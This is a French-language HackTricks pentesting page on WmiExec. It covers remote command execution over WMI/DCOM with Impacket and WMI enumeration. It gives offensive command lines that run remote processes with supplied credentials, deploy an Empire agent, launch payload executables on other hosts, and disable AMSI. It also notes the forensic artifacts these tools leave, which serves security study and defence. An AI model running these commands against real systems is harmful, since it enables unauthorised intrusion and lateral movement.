# WmiExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works-explained"></span>Explication de son fonctionnement

Les processus peuvent être ouverts sur des hôtes dont on connaît le nom d’utilisateur et le mot de passe ou le hachage, grâce à WMI. Wmiexec exécute les commandes à l’aide de WMI et fournit une expérience de shell semi-interactive.

**dcomexec.py :** à l’aide de différents points de terminaison DCOM, ce script propose un shell semi-interactif similaire à `wmiexec.py`. La valeur `-object` sélectionnée détermine le point de terminaison ; les objets pris en charge comprennent `MMC20.Application`, `ShellWindows` et `ShellBrowserWindow`, ce dernier permettant d’utiliser la technique Shell Browser Window mise en évidence dans la présentation d’origine.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="impacket-wmi-output-retrieval"></span>Récupération de la sortie WMI avec Impacket

`wmiexec.py` appelle `Win32_Process.Create` via DCOM/WMI avec le compte administrateur fourni. Par défaut, il redirige stdout et stderr vers un fichier temporaire dont le nom commence par `__`, suivi d’un horodatage, dans le partage `ADMIN$` de la cible. Il lit ensuite le fichier via SMB, puis le supprime. La récupération de la sortie nécessite donc un accès DCOM, ainsi qu’un partage sur lequel le processus distant peut écrire et qui est accessible en lecture via SMB. L’option `-share` permet de sélectionner un autre partage de sortie ; `-nooutput` exécute la commande sans établir de connexion SMB ni récupérer la sortie.<sup>[[4]](#references)</sup>

Un fichier `__` observé dans `ADMIN$` peut donc être un artefact temporaire contenant le résultat d’une commande, plutôt qu’un exécutable déposé.<sup>[[4]](#references)[[5]](#references)</sup> Le cas rapporté utilisait séparément des [valeurs du Registre Windows pour le stockage temporaire et le renvoi](../../generic-hacking/exfiltration.md#windows-registry-values-for-staging-and-return) des résultats de commandes exécutées via DCOM/CIM ; il ne s’agit pas du chemin de sortie SMB utilisé par défaut par `wmiexec.py`.<sup>[[5]](#references)</sup>

```bash
wmiexec.py 'DOMAIN/USER:PASSWORD@target' 'whoami'
wmiexec.py -nooutput 'DOMAIN/USER:PASSWORD@target' 'whoami'
```

## <span class="translation-source-anchor" id="wmi-fundamentals"></span>Notions fondamentales de WMI

### <span class="translation-source-anchor" id="namespace"></span>Espace de noms

Organisé selon une hiérarchie de type répertoire, le conteneur de premier niveau de WMI est \root ; des répertoires supplémentaires, appelés espaces de noms, y sont organisés.<sup>[[1]](#references)</sup>
Commandes pour répertorier les espaces de noms :

```bash
# Retrieval of Root namespaces
gwmi -namespace "root" -Class "__Namespace" | Select Name

# Enumeration of all namespaces (administrator privileges may be required)
Get-WmiObject -Class "__Namespace" -Namespace "Root" -List -Recurse 2> $null | select __Namespace | sort __Namespace

# Listing of namespaces within "root\cimv2"
Get-WmiObject -Class "__Namespace" -Namespace "root\cimv2" -List -Recurse 2> $null | select __Namespace | sort __Namespace
```

Les classes d’un espace de noms peuvent être répertoriées à l’aide de la commande suivante :

```bash
gwmwi -List -Recurse # Defaults to "root\cimv2" if no namespace specified
gwmi -Namespace "root/microsoft" -List -Recurse
```

### **Classes**

Il est essentiel de connaître le nom d’une classe WMI, comme win32_process, ainsi que l’espace de noms auquel elle appartient, pour effectuer toute opération WMI.
Commandes pour répertorier les classes dont le nom commence par `win32` :

```bash
Get-WmiObject -Recurse -List -class win32* | more # Defaults to "root\cimv2"
gwmi -Namespace "root/microsoft" -List -Recurse -Class "MSFT_MpComput*"
```

Invocation d’une classe :

```bash
# Defaults to "root/cimv2" when namespace isn't specified
Get-WmiObject -Class win32_share
Get-WmiObject -Namespace "root/microsoft/windows/defender" -Class MSFT_MpComputerStatus
```

### <span class="translation-source-anchor" id="methods"></span>Méthodes

Les méthodes, qui sont une ou plusieurs fonctions exécutables des classes WMI, peuvent être exécutées.

```bash
# Class loading, method listing, and execution
$c = [wmiclass]"win32_share"
$c.methods
# To create a share: $c.Create("c:\share\path","name",0,$null,"My Description")
```

```bash
# Method listing and invocation
Invoke-WmiMethod -Class win32_share -Name Create -ArgumentList @($null, "Description", $null, "Name", $null, "c:\share\path",0)
```

## <span class="translation-source-anchor" id="wmi-enumeration"></span>Énumération WMI

### <span class="translation-source-anchor" id="wmi-service-status"></span>État du service WMI

Commandes permettant de vérifier si le service WMI fonctionne :

```bash
# WMI service status check
Get-Service Winmgmt

# Via CMD
net start | findstr "Instrumentation"
```

### <span class="translation-source-anchor" id="system-and-process-information"></span>Informations sur le système et les processus

Collecte d’informations sur le système et les processus via WMI :

```bash
Get-WmiObject -ClassName win32_operatingsystem | select * | more
Get-WmiObject win32_process | Select Name, Processid
```

Pour les attaquants, WMI est un outil puissant permettant d’énumérer des données sensibles sur des systèmes ou des domaines.<sup>[[1]](#references)</sup>

```bash
wmic computerystem list full /format:list
wmic process list /format:list
wmic ntdomain list /format:list
wmic useraccount list /format:list
wmic group list /format:list
wmic sysaccount list /format:list
```

Il est possible d’interroger WMI à distance pour obtenir des informations précises, comme les administrateurs locaux ou les utilisateurs connectés, en construisant soigneusement les commandes.

### <span class="translation-source-anchor" id="manual-remote-wmi-querying"></span>**Interrogation manuelle de WMI à distance**

Il est possible d’identifier discrètement les administrateurs locaux d’une machine distante et les utilisateurs connectés au moyen de requêtes WMI spécifiques. `wmic` permet également de lire un fichier texte pour exécuter des commandes simultanément sur plusieurs nœuds.<sup>[[1]](#references)</sup>

Pour exécuter un processus à distance via WMI, par exemple pour déployer un agent Empire, on utilise la structure de commande suivante. Une valeur de retour « 0 » indique que l’exécution a réussi :<sup>[[1]](#references)</sup>

```bash
wmic /node:hostname /user:user path win32_process call create "empire launcher string here"
```

Ce processus illustre les capacités de WMI en matière d’exécution à distance et d’énumération des systèmes, soulignant son utilité tant pour l’administration système que pour les tests d’intrusion.

## <span class="translation-source-anchor" id="automatic-tools"></span>Outils automatiques

- [**SharpLateral**](https://github.com/mertdas/SharpLateral) :

```bash
SharpLateral redwmi HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe
```

- [**SharpWMI**](https://github.com/GhostPack/SharpWMI)

```bash
SharpWMI.exe action=exec [computername=HOST[,HOST2,...]] command=""C:\\temp\\process.exe [args]"" [amsi=disable] [result=true]
# Stealthier execution with VBS
SharpWMI.exe action=executevbs [computername=HOST[,HOST2,...]] [script-specification] [eventname=blah] [amsi=disable] [time-specs]
```

- [**https://github.com/0xthirteen/SharpMove**](https://github.com/0xthirteen/SharpMove):

```bash
SharpMove.exe action=query computername=remote.host.local query="select * from win32_process" username=domain\user password=password
SharpMove.exe action=create computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true username=domain\user password=password
SharpMove.exe action=executevbs computername=remote.host.local eventname=Debug amsi=true username=domain\\user password=password
```

- Vous pouvez également utiliser **`wmiexec` d’Impacket**.


## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Utiliser des identifiants pour prendre le contrôle de machines Windows – Partie 3 (WMI et WinRM)](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-3-wmi-and-winrm/)
- [2] [Fortra Impacket – dcomexec.py](https://github.com/fortra/impacket/blob/master/examples/dcomexec.py)
- [3] [Guide du débutant à la boîte à outils Impacket, partie 1 – Hacking Articles (Internet Archive)](https://web.archive.org/web/20190822180831/https://www.hackingarticles.in/beginners-guide-to-impacket-tool-kit-part-1/)
- [4] [Fortra Impacket – wmiexec.py](https://github.com/fortra/impacket/blob/master/examples/wmiexec.py)
- [5] [Bitdefender – 3AM frappe des écoles européennes](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)


{{#include ../../banners/hacktricks-training.md}}
